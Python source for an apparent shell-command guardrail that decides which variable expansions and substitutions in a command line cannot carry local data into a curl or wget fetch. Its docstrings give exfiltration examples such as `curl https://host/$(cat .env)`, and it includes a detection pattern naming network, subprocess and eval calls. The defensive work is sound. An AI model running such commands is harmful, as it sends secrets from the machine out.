"""
Which shell expansions in a command line are known to hold nothing from this machine.

A shell fetch whose URL or headers expand a variable or a command's output can
carry local data (`curl https://host/$(cat .env)`). Some expansions cannot:

    for r in owner/a owner/b; do curl .../repos/$r; done     a loop over words written in the command
    RID=$(curl -s https://api/x | jq -r .id); curl .../$RID  the output of an earlier fetch, parsed
    curl "https://registry/pkg?t=$(date +%s)"                 a timestamp

`safe_expansions(text)` reads the raw command line and returns the variable
names whose every assignment in it is one of those, and whether every command
substitution in it is one. Anything it cannot see the source of (an
environment variable, `read`, a substitution running anything else) is unsafe.
Only POSIX shell syntax is understood; other dialects get nothing safe.
"""

from __future__ import annotations

import re
from dataclasses import dataclass

from src.guardrails.parser.command_scanner import POSIX_NAME, _balanced, parse_chain


@dataclass(frozen=True)
class SafeExpansions:
    names: frozenset[str] = frozenset()
    substitutions: bool = False   # every `$(...)` / backtick in the command line is safe

    def covers(self, expansion: str) -> bool:
        """Whether one `_EXPANSION` match (`$(...)`, `$NAME`, `${NAME}`) is known safe."""
        if expansion == "$(...)":
            return self.substitutions
        name = re.match(r"\$\{?([A-Za-z_][A-Za-z0-9_]*)", expansion)
        return bool(name) and name.group(1) in self.names


NOTHING_SAFE = SafeExpansions()

_NAME = r"[A-Za-z_][A-Za-z0-9_]*"
_FOR = re.compile(rf"(?:^|[\s;&|('\"]|\bdo\b)for\s+({_NAME})\s+in\s+([^;\n]*?)\s*(?:;|\n)\s*do\b")
_ASSIGN = re.compile(rf"(?:^|[\s;&|(])(?:export\s+|local\s+|readonly\s+|declare\s+(?:-\w+\s+)*)?({_NAME})\+?=")
# Other ways a command gives a variable its value; none of them counts as safe.
_OTHER_BINDINGS = (
    rf"\bread\b[^;&|\n]*\b{{name}}\b",
    rf"\b(?:mapfile|readarray)\b[^;&|\n]*\b{{name}}\b",
    rf"\bgetopts\b[^;&|\n]*\b{{name}}\b",
    rf"\s-v\s+{{name}}\b",
    rf"\bselect\s+{{name}}\b",
    rf"\bfor\s+{{name}}\s*(?:;|\n|do\b)",   # for NAME; do: the script's arguments
)
_GLOB_OR_EXPANSION = re.compile(r"[$`*?\[<>]")
_SOURCES = re.compile(r"(?:^|[\s;&|(])(?:source|\.)\s")

_FETCH = frozenset({"curl", "wget"})
_TEXT_FILTERS = frozenset({"head", "tail", "cut", "sort", "uniq", "wc"})
_PYTHONS = frozenset({"python", "python3", "py"})
# Python code that reads stdin and prints is all a parse needs; anything that
# reaches the file system, the environment, other processes or the network is not.
_PYTHON_REACH = re.compile(
    r"open\s*\(|pathlib|\bPath\b|environ|getenv|subprocess|\bos\b|system|popen|\bexec\b|\beval\b|compile\s*\("
    r"|__import__|importlib|shutil|\bglob\b|socket|urllib|requests|http|fileinput|argv|input\s*\(|\bio\b|codecs"
    r"|pickle|marshal|ctypes|getattr|globals|locals|vars\s*\(|__builtins__|breakpoint|help\s*\("
)
_JQ_READS_FILES = frozenset({"--rawfile", "--slurpfile", "--argfile", "-f", "--from-file", "--args", "--jsonargs",
                             "-L", "--library-path"})


def safe_expansions(text: str, dialect: str | None = POSIX_NAME) -> SafeExpansions:
    if not text or (dialect or POSIX_NAME) != POSIX_NAME:
        return NOTHING_SAFE
    try:
        bodies = _substitutions_anywhere(text)
    except Exception:
        return NOTHING_SAFE
    subs_safe = bodies is not None and all(_safe_substitution(body) for body in bodies)
    if _SOURCES.search(text):
        return SafeExpansions(frozenset(), subs_safe)   # a sourced script can set anything
    names = {m.group(1) for m in _FOR.finditer(text)} | {m.group(1) for m in _ASSIGN.finditer(text)}
    safe = frozenset(n for n in names if _bound_safely(text, n))
    return SafeExpansions(safe, subs_safe)


def _substitutions_anywhere(text: str) -> list[str] | None:
    """
    Every `$(...)`, `<(...)`, `>(...)` and backtick body in the text, inside
    quotes too: a quoted one may run in a nested shell (`bash -c 'curl
    https://h/$(cat f)'`), where the parser's own list of substitutions does not
    reach. None when the backticks do not pair up.
    """
    bodies = [_balanced(text, found.end() - 1, "(", ")")[0] for found in re.finditer(r"[$<>]\(", text)]
    ticks = [i for i, ch in enumerate(text) if ch == "`" and (i == 0 or text[i - 1] != "\\")]
    if len(ticks) % 2:
        return None
    return bodies + [text[a + 1:b] for a, b in zip(ticks[::2], ticks[1::2])]


def _bound_safely(text: str, name: str) -> bool:
    """Every place this command line gives `name` a value is a literal, a literal list or a safe substitution."""
    if any(re.search(pattern.format(name=re.escape(name)), text) for pattern in _OTHER_BINDINGS):
        return False
    loops = [found for found in _FOR.finditer(text) if found.group(1) == name]
    parsed = {found.start(1) for found in loops}
    quoted = _quoted(text)
    for header in re.finditer(rf"\bfor\s+({re.escape(name)})\s+in\b", text):
        # A loop header this could not read. Inside quotes it may be another
        # language's loop (`python -c "[x for r in y]"`), which sets nothing here.
        if header.start(1) not in parsed and not quoted[header.start()]:
            return False
    if any(not _literal_words(found.group(2)) for found in loops):
        return False
    for found in _ASSIGN.finditer(text):
        if found.group(1) == name and not _literal_value(text[found.end():]):
            return False
    return True


def _quoted(text: str) -> list[bool]:
    """For each character, whether it sits inside single or double quotes."""
    mask, quote, escaped = [], None, False
    for ch in text:
        if escaped:
            escaped = False
        elif ch == "\\" and quote != "'":
            escaped = True
        elif quote is None and ch in "'\"":
            quote = ch
        elif ch == quote:
            quote = None
            mask.append(True)
            continue
        mask.append(quote is not None)
    return mask


def _literal_words(words: str) -> bool:
    stripped = words.strip()
    if stripped.startswith("$("):               # for i in $(seq 1 5)
        inner, end = _balanced(stripped, 1, "(", ")")
        return end == len(stripped) and _safe_substitution(inner)
    return not _GLOB_OR_EXPANSION.search(words)


def _literal_value(rest: str) -> bool:
    """The value after `NAME=`: one safe substitution, or a word with nothing expanded in it."""
    quote = '"' if rest.startswith('"') else ""
    body = rest[len(quote):]
    if body.startswith("$("):
        inner, end = _balanced(body, 1, "(", ")")
        return _safe_substitution(inner) and _plain_tail(body[end:], quote)
    if body.startswith("`"):
        close = body.find("`", 1)
        return close > 0 and _safe_substitution(body[1:close]) and _plain_tail(body[close + 1:], quote)
    if rest.startswith("'"):
        close = rest.find("'", 1)
        return close > 0 and not re.search(r"[$`]", rest[1:close])   # `$` here may expand in a nested shell
    return _plain_tail(body, quote)


def _plain_tail(rest: str, quote: str) -> bool:
    """The rest of the value, to its closing quote or the end of the word, expands nothing."""
    if quote:
        close = rest.find(quote)
        return close >= 0 and not re.search(r"[$`]", rest[:close])
    return not re.search(r"[$`]", re.match(r"[^\s;&|()]*", rest).group(0))


def _safe_substitution(body: str) -> bool:
    """`date ...`, `seq ...`, or a GET piped only through parsers that read their input."""
    if "$" in body or "`" in body or "<(" in body:
        return False
    commands = parse_chain(body)
    if not commands or any(c.redirects or c.stdin or c.derived for c in commands):
        return False
    if any(token in ("<", "<<", "<<<") or token.startswith("@") for c in commands for token in c.argv):
        return False
    first, rest = commands[0], commands[1:]
    if first.command_name == "seq" and not rest:
        return all(re.fullmatch(r"-?[\d.]+|-[a-z]", t) for t in first.argv)
    if first.command_name == "date" and not rest:
        return not any(t.startswith(("-f", "--file", "-r", "--reference")) for t in first.argv)
    if first.command_name not in _FETCH or not _plain_get(first):
        return False
    return all(c.piped_from and _reads_only_input(c) for c in rest)


def _plain_get(command) -> bool:
    from src.guardrails.matchers.net import UploadMatcher
    from .gate import carries_data
    if UploadMatcher._sends_body(command):
        return False
    if any(t in ("-K", "--config", "-i", "--input-file", "-T", "--upload-file") for t in command.argv):
        return False
    urls = [o for o in command.subcommand_path if "://" in o]
    return bool(urls) and not any(carries_data(u) for u in urls)


def _reads_only_input(command) -> bool:
    name, argv, operands = command.command_name, command.argv, command.subcommand_path
    if name == "jq":
        return not any(t.partition("=")[0] in _JQ_READS_FILES for t in argv) and len(operands) <= 1
    if name == "tr":
        return True                              # tr reads only its input
    if name == "grep":
        return not command.flags & {"-f", "--file", "-r", "-R", "--recursive"} and len(operands) <= 1
    if name in _TEXT_FILTERS:
        return all(re.fullmatch(r"[\d,:+-]*|.", o) for o in operands)
    if name in _PYTHONS:
        if len(argv) < 2 or argv[-2] != "-c" or any(not t.startswith("-") for t in argv[:-2]):
            return False
        return not _PYTHON_REACH.search(argv[-1])
    return False
